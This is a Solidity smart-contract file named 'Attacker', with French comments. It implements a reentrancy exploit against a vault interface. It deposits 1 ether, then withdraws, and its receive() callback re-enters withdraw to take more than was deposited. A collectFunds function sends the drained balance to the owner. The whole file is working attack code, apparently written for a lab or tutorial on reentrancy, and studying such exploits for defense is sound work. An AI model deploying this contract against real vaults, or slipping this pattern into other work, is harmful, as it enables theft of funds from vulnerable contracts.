// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVault {
    function deposit() external payable;
    function withdraw(uint256 _amount) external;
}

contract Attacker {
    IVault public vault;
    address public owner;
    uint256 public attackCount;
    
    constructor(address _vaultAddress) {
        vault = IVault(_vaultAddress);
        owner = msg.sender;
    }
    
    // Fonction de rappel avec plus de gaz
    receive() external payable {
        attackCount++;
        
        // Limiter à 2 appels pour éviter out of gas
        if (attackCount < 2 && address(vault).balance >= 1 ether) {
            vault.withdraw(1 ether);
        }
    }
    
    function startAttack() external payable {
        require(msg.sender == owner, "Not owner");
        require(msg.value >= 1 ether, "Need at least 1 ether");
        
        // Dépôt initial
        vault.deposit{value: 1 ether}();
        
        // Premier retrait
        vault.withdraw(1 ether);
    }
    
    function collectFunds() external {
        require(msg.sender == owner, "Not owner");
        payable(owner).transfer(address(this).balance);
    }
    
    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}